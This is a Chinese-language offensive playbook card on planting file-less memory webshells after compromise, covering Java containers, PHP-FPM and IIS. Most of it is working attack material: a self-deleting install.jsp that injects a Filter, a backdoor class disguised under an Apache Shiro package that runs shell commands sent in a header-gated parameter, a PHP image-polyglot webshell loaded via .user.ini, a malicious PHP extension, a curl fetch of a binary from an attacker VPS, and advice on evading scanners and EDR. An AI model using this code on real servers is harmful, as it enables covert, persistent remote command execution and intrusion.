---
name: memory-shell-implant
aliases: ["不落文件的内存马", "磁盘上不能留马怎么办", "内存shell怎么驻留", "反序列化只能回显一次"]
description: >-
  服务端驻留但不想落文件。触发：磁盘上一个马都会被删/被扫描器点名、`find -mtime` 一查就露、
  原上传点马上要修、只剩一次反序列化回显、已经有 webshell 但要求「磁盘上不留任何可被 find 到的实体」。
  产出：Java（Filter/Servlet/Listener/Agent）、PHP、.NET 三平台的选型判据与落地步骤。
group: postexp
chain_stage: ⑪ 拿权后
absorbed:
  - MEMORY-SHELL（Java 七种 / PHP 四种 / .NET 三种 / Node·Python 两种 / 注入手法 / 检测对抗）
  - webshell-evasion-and-memory-shell（静态免杀 + 流量免杀 + 内存驻留 + 检测查杀四层）
  - pic-shellcode-agent（Agent 型落地段）
version: 1.0.0
---
# 内存马与进程内驻留
## 一、触发信号
- 已能**执行一次代码**：反序列化回显、任意文件上传、表达式注入、一个已落地的 webshell、Actuator 可写
- 目标是 Java 容器：响应头 `Server: Apache-Coyote/1.1`、`/manager/html` 可访问、报错栈出现 `org.apache.catalina.core.StandardContext`、`catalina.*` 进程
- PHP-FPM：`php -i | grep -E 'Server API|user_ini.filename|open_basedir'` 返回 `FPM/FastCGI` 与 `.user.ini`
- .NET：IIS 8.5/10，`w3wp.exe` 在线，能上传 `.aspx` 或能对 `w3wp` 做 CLR 注入
- 需求症状：磁盘不留文件、要躲 `find -mtime` 与 webshell 扫描器、上传目录会被清空、原漏洞会被补
- 已知会重启：内存马随进程消失 → 需要额外一层落地持久化配合；`jcmd`/`arthas` 不可用而目标跑 JRE → Agent 型走不通
- 返回码参考：`java.lang.ClassNotFoundException: org.apache.tomcat.util.descriptor.web.FilterDef`（Tomcat 版本不匹配）、`AttachNotSupportedException`（JRE / `jdk.attach.allowAttachSelf=false`）
## 二、判据
| 级别 | 判定条件（门槛写死） | 记什么 |
|---|---|---|
| `confirmed` | 三条**同时**成立：① 断开原入口（删掉上传的 jsp/aspx、关掉原 webshell）后，用内存马自己的 header+参数触发仍拿到回显；② 磁盘上没有对应实体（`grep -ril '<类名/特征串>' /` 无、`find / -xdev -newermt` 无）；③ 进程里能看到你的类（`jcmd <PID> GC.class_histogram \| grep -c <类名>` 非 0） | 中间件 + 类型 + 触发 header + 三条验证命令与回显 |
| `unverified` | 只有 header 回显；没验证磁盘无文件，或没验证「原入口断开后仍活」（回显先怀疑来自你上传的那个 jsp） | 只进台账 |
| `hint` | 只在原 webshell 会话存活期间才有回显；`getValves()`/`filterConfigs` 里多一项但类型不在你的名单里 | 记线索 |
| `false-positive` | 回显来自上游反代/CDN 缓存（同一请求结果完全一致且时间戳不变）；`X-Dbg-Trace: 1` 是目标本来就有的调试头；Spring `/actuator/mappings` 里能看到你注入的 handler（说明 actuator 对外，等于自曝而非隐蔽成功）；`GC.class_histogram` 命中的是正常业务 jar 里的同名类 | 记排除原因 |
硬门槛：**「磁盘无实体」与「原入口断开后仍活」缺一条就只能记 `unverified`**。
## 三、命令
### 3.1 选型判据（第一原则：优先不新增任何可枚举对象）
| 中间件 | 已有权限 | 选哪种 | 为什么 / 前置 |
|---|---|---|---|
| Tomcat 8/9/10 | 反序列化（CC/CB） | `TemplatesImpl` + 静态块 → `addFilterDef`+`filterStart` | classpath 需有 `tomcat-*`；`filterStart` 必须反射调 |
| Tomcat | 上传 JSP | JSP 里 `defineClass` 装 **Valve**，装完自删 | Valve 不进 `filterConfigs`，只在 `getValves()` 多一项，最隐蔽 |
| Tomcat | 只能执行一条命令 | `ServletRequestListener` | 无 Response → 盲执行或 `setAttribute` + 错误页回显 |
| Spring Boot | `/actuator/env` 可写 | `RequestMappingHandlerMapping.registerMapping` | 装完要处理 `/actuator/mappings` 暴露面 |
| Spring 非 Boot | 反序列化 | 头插自定义 `HandlerMapping` 到 `DispatcherServlet.handlerMappings` | 版本无关，需 `wac.getBean(DispatcherServlet.class)` |
| WebLogic 12c | T3/IIOP 反序列化 | `ServletContext.addFilter`（12.1.3+ 动态注册） | 类加载器是 `weblogic.servlet.internal.*`，`CtxUtil` 要换实现 |
| Tomcat/JBoss | 已有 webshell | 冰蝎 `FilterShell` / 哥斯拉 `Tomcat(Valve)` 注入器一键注入 | 注入器用完必删；Valve 型在 `getValves()` 必现 |
| IIS/ASP.NET | 上传 aspx 或能 `execute-assembly` | CLR 注入 `w3wp` + 反射挂 `HttpApplication.BeginRequest` | 位数必须匹配；池化实例会失效 → 配 `web.config` 持久 |
| Nginx+PHP-FPM | 任意文件写 | `.user.ini` + `auto_prepend_file` 指向图片马 | `open_basedir`、`user_ini.filename` 是硬前置；300 秒缓存 |
| Nginx+PHP-FPM | 能改 `php.ini` / 能编译 | `zend_execute_ex` 扩展，或 OPcache 投毒 | 扩展需 reload FPM；投毒要求 `file_cache` 可写 + `validate_timestamps=0` |
| JVM（任意） | 有 JDK + 可写 `/tmp` | **Agent 型**（`agentmain` + `Instrumentation`） | 唯一能在「无上传点、无反序列化点」时植入的路；需 attach 权限 |
### 3.2 Java Filter 型（最常用，一步到位）
```java
// install.jsp —— 放 webapps/ROOT/，访问一次后自删。类字节码预先 base64 进去
<%@ page import="java.lang.reflect.*,org.apache.catalina.core.*,javax.servlet.*" %>
<%
  ServletContext sc = request.getServletContext();
  Field f = sc.getClass().getDeclaredField("context"); f.setAccessible(true);
  Object ac = f.get(sc);
  f = ac.getClass().getDeclaredField("context"); f.setAccessible(true);
  StandardContext ctx = (StandardContext) f.get(ac);
  byte[] b = java.util.Base64.getDecoder().decode("<B64_OF_aB3dE9fG.class>");
  Class<?> c = new ClassLoader(){
      Class<?> d(byte[] x){ return defineClass("org.apache.shiro.web.servlet.aB3dE9fG", x, 0, x.length); }
  }.d(b);
  Filter flt = (Filter) c.getDeclaredConstructor().newInstance();
  org.apache.tomcat.util.descriptor.web.FilterDef fd = new org.apache.tomcat.util.descriptor.web.FilterDef();
  fd.setFilterName("aB3dE9fG"); fd.setFilter(flt); fd.setFilterClass("org.apache.shiro.web.servlet.aB3dE9fG");
  ctx.addFilterDef(fd); org.apache.tomcat.util.descriptor.web.FilterMap fm = new org.apache.tomcat.util.descriptor.web.FilterMap();
  fm.addURLPattern("/*"); fm.setFilterName("aB3dE9fG");
  ctx.addFilterMap(fm);
  ctx.getClass().getMethod("filterStart").invoke(ctx);      // 这一句不调，Filter 永不触发
  out.print("installed:" + ctx.findFilterConfig("aB3dE9fG"));
  new java.io.File(application.getRealPath("/install.jsp")).delete();
%>
```
```java
// 马本体编译成 aB3dE9fG.class，包名伪装成既有 jar 的包
package org.apache.shiro.web.servlet;              // 伪装包名，类名 8 位随机
import javax.servlet.*; import javax.servlet.http.*; import java.io.*;
public class aB3dE9fG implements Filter {
  public void init(FilterConfig c) {} public void destroy() {}
  public void doFilter(ServletRequest req, ServletResponse resp, FilterChain chain) throws IOException, ServletException {
    HttpServletRequest r = (HttpServletRequest) req; HttpServletResponse w = (HttpServletResponse) resp;
    if ("1".equals(r.getHeader("X-Dbg-Trace")) && r.getParameter("q") != null) {   // header+参数双条件
      try {
        boolean win = System.getProperty("os.name").toLowerCase().contains("win");
        Process p = Runtime.getRuntime().exec(win ? new String[]{"cmd.exe","/c",r.getParameter("q")}
                                                  : new String[]{"/bin/sh","-c",r.getParameter("q")});
        ByteArrayOutputStream bo = new ByteArrayOutputStream(); byte[] buf = new byte[4096]; int n;
        while ((n = p.getInputStream().read(buf)) > 0) bo.write(buf, 0, n);
        p.waitFor(); w.getOutputStream().write(bo.toByteArray()); return;             // 命中后不回业务链
      } catch (Throwable ignored) {}
    }
    chain.doFilter(req, resp);                                                       // 不命中就正常放行
  }
}
```
Servlet 型差别是 `ctx.addChild(new Wrapper())` 并 `setLoadOnStartup`；Listener 型走 `ctx.addApplicationEventListener()`，**拿不到 Response**，只能盲执行或用 `setAttribute` + 错误页回显。
### 3.3 Java Agent 型（无上传点、无反序列化点时的唯一路）
```bash
javac -source 8 -target 8 -cp "<JDK>/lib/tools.jar" Agent.java
printf 'Manifest-Version: 1.0\nAgent-Class: ag.X\nCan-Retransform-Classes: true\n' > m.txt
jar cfm agent.jar m.txt ag/X.class
PID=$(pgrep -f 'catalina|org.apache.catalina.startup.Bootstrap' | head -1)
java -cp "<JDK>/lib/tools.jar" com.sun.tools.attach.VirtualMachine 2>/dev/null || echo "无 JDK → 此路不通"
curl -fsS http://<VPS>/jattach -o /tmp/jattach && chmod 700 /tmp/jattach      # 静态单文件，不依赖 JDK
/tmp/jattach $PID load instrument false /tmp/agent.jar
ls -la /tmp/.java_pid$PID            # attach socket，存在即已被 attach 过
```
### 3.4 Java 验证与清理
```bash
curl -s -H 'X-Dbg-Trace: 1' 'http://<TARGET>:8080/?q=id'          # 期望 uid=...
jcmd <PID> GC.class_histogram | grep -c aB3dE9fG                    # 期望 >=1
jcmd <PID> VM.classloader_stats | head                              # 多出一个匿名 classloader
grep -ril 'aB3dE9fG' /var/lib/tomcat* /opt/tomcat /usr/share/tomcat* 2>/dev/null   # 期望无输出
find / -xdev -name 'install.jsp' -o -name '*.jsp' -newermt '-2 hours' 2>/dev/null | head
# 清理（内存马只能卸 classloader 或重启）
curl -s -u '<MGR>:<PASS>' 'http://<TARGET>:8080/manager/text/stop?path=/ROOT'      # 卸应用即卸类
systemctl restart tomcat 2>/dev/null || /opt/tomcat/bin/shutdown.sh
jcmd <PID> GC.run                                                   # 不会卸载类，类随 classloader 活
```
### 3.5 PHP `.user.ini` + 图片马（最省事）与扩展型（最彻底）
```bash
printf 'auto_prepend_file = /var/www/html/uploads/logo.jpg\n' > /var/www/html/.user.ini   # 只对 CGI/FPM 生效
chmod 644 /var/www/html/.user.ini
printf '\xff\xd8\xff\xe0' > /var/www/html/uploads/logo.jpg
cat >> /var/www/html/uploads/logo.jpg <<'EOF'
<?php if(isset($_SERVER['HTTP_X_DBG_TRACE'],$_GET['q'])){ob_start();system($_GET['q']);$o=ob_get_clean();header('Content-Type: text/plain');echo $o;exit;} ?>
EOF
curl -s -H 'X-Dbg-Trace: 1' 'http://<TARGET>/?q=id'     # user_ini.cache_ttl 默认 300 秒，没到点不通是缓存
find /var/www/html -name '.user.ini'; grep -rl 'HTTP_X_DBG_TRACE' /var/www/html --include='*.php' 2>/dev/null
# 扩展型：zend_execute_ex hook，需要 php-dev 与 reload 权限
cd /tmp/evil && phpize && ./configure --with-php-config="$(command -v php-config)" && make -j4
EXTDIR=$(php -r 'echo ini_get("extension_dir");'); cp modules/evil.so "$EXTDIR/evil.so"
echo 'extension=evil.so' > /etc/php/8.2/fpm/conf.d/99-evil.ini
systemctl reload php8.2-fpm && php -m | grep -i evil
# 清理
rm -f /var/www/html/.user.ini /var/www/html/uploads/logo.jpg /etc/php/*/fpm/conf.d/99-evil.ini "$EXTDIR/evil.so"
systemctl reload php*-fpm 2>/dev/null; php -m | grep -ci evil          # 期望 0
```
### 3.6 .NET `HttpModule` 注册 / 反射挂事件
```powershell
# A. 纯内存：execute-assembly 把 Inject.dll 送进 w3wp，反射挂当前 HttpApplication 事件（池回收即失效）
# B. 落盘 + 持久：web.config 加 module，池回收后仍在，但磁盘上多了文件
& "$env:windir\System32\inetsrv\appcmd.exe" list apps
& "$env:windir\System32\inetsrv\appcmd.exe" add module /name:EvilModule /type:"Evil.HttpModule, Evil" /app.name:"Default Web Site/"
& "$env:windir\System32\inetsrv\appcmd.exe" list modules /name:EvilModule
& "$env:windir\System32\inetsrv\appcmd.exe" recycle apppool "DefaultAppPool"
(Invoke-WebRequest -Uri "http://<TARGET>/" -Headers @{"X-Dbg-Trace"="1"} -UseBasicParsing).Content   # 验证
# 清理
& "$env:windir\System32\inetsrv\appcmd.exe" delete module /name:EvilModule /app.name:"Default Web Site/"
& "$env:windir\System32\inetsrv\appcmd.exe" recycle apppool "DefaultAppPool"
Remove-Item "C:\inetpub\wwwroot\bin\Evil.dll" -Force -ErrorAction SilentlyContinue
Select-String -Path "C:\inetpub\wwwroot\web.config" -Pattern 'EvilModule'    # 期望无输出
```
## 四、升级路径
| 拿到什么 | 下一步 | 交给谁 |
|---|---|---|
| 进程内可执行 | 把 HTTP 通道变成隧道 | `tunnel-c2`（suo5 走的就是这个马） |
| 进程身份是 root/SYSTEM | 凭证收割 | `host-credential-harvest` |
| 进程身份是 www-data | 抬权 | `linux-lpe` |
| 重启就会失 | 补一层落地持久化 | `linux-persistence` / `windows-persistence` |
| 类名被 EDR 抓到 / 进程被 kill | 换免杀与无文件加载 | `av-edr-evasion` |
| 拿到容器 env 里的 AK/SK | 云面 | `cloud-iam-privesc` |
| 能读 `/actuator/env` 且可写 | 直接 Spring 型注入 | 本卡 3.1 第 4 行 |
| 要交给用户直连的入口 | 换成冰蝎/哥斯拉加密马 | `tunnel-c2` 的 WebShell 段 |
## 五、常见假阴性
1. **`.user.ini` 是 FPM/CGI 专属**：`mod_php` 只吃 `.htaccess`；且 `user_ini.cache_ttl` 默认 300 秒，改完立刻请求不通是缓存不是失败。
2. **`open_basedir` 不含 `auto_prepend_file` 的路径**：静默失效，日志里只有一条 warning，不报错。
3. **`addFilterDef` 之后不调 `filterStart()`**：`filterConfigs` 里没有，请求根本不进你的 filter——看起来装上了，实际没有。
4. **`GC.class_histogram` 没命中不等于没装**：懒加载的类不实例化就不出现在直方图里，或类名伪装成既有包名；用 `VM.classloader_stats` + 「磁盘 jar 差集」交叉验。
5. **只测 header 回显、不测「原入口断开后还在」**：大量「成功」其实是你上传的 jsp 在应答。把 jsp 删掉再测一次。
6. **.NET 反射挂 `HttpApplication` 事件会随应用池回收消失**：池化实例回收后事件没了，误判「注入失败」；要持久就配 `web.config` 的 module。
7. **Agent 型在 JRE 上不可用**：没有 `tools.jar` 会 `AttachNotSupportedException`；JDK 9+ 还有 `jdk.attach.allowAttachSelf=false`。用 `jattach` 静态二进制绕开 JDK 依赖。
8. **PHP 扩展需要 `phpize`（php-dev）**：生产机常只装 `php-fpm`，没有头文件，编译直接失败，别据此判定「没有内存马条件」。
## 六、清理与留痕
- 内存马本体无文件痕迹，但留三条：① `GC.class_histogram` 里有你的类名；② `VM.classloader_stats` 多一个匿名 classloader；③ 触发 header 在 `access.log` 里是一条普通 200 请求。清干净 = 重启 context / JVM。
- 落盘的临时 jsp（`install.jsp`）必须自删，且它在 `access.log` 里有一条 200 记录——报告里要写这条 URL 与时间。
- PHP 路：`.user.ini` + 图片马两件都要删；`user_ini.cache_ttl` 窗口内改完仍生效，要 `systemctl reload php-fpm` 才立即失效。
- .NET 路：`web.config` 里的 `<add name="EvilModule">` 必须删，`appcmd recycle apppool` 之后才真正卸载；`bin\Evil.dll` 一并删。
- 交付前跑一次「磁盘上有没有我」：`find / -xdev -newermt '-24 hours' -type f 2>/dev/null | grep -vE '^/(proc|sys|dev|run)'`。
- 中间件用完必删：`/tmp/evil`（扩展源码）、`/tmp/agent.jar`、`/tmp/jattach`、`/tmp/.java_pid<PID>`。
## 七、与相邻卡分工
本卡只管「进程内、磁盘无实体」的驻留；落地型驻留归 `linux-persistence` / `windows-persistence`，落地文件被查杀归 `av-edr-evasion`，把 HTTP 通道变成可用的内网通道归 `tunnel-c2`。
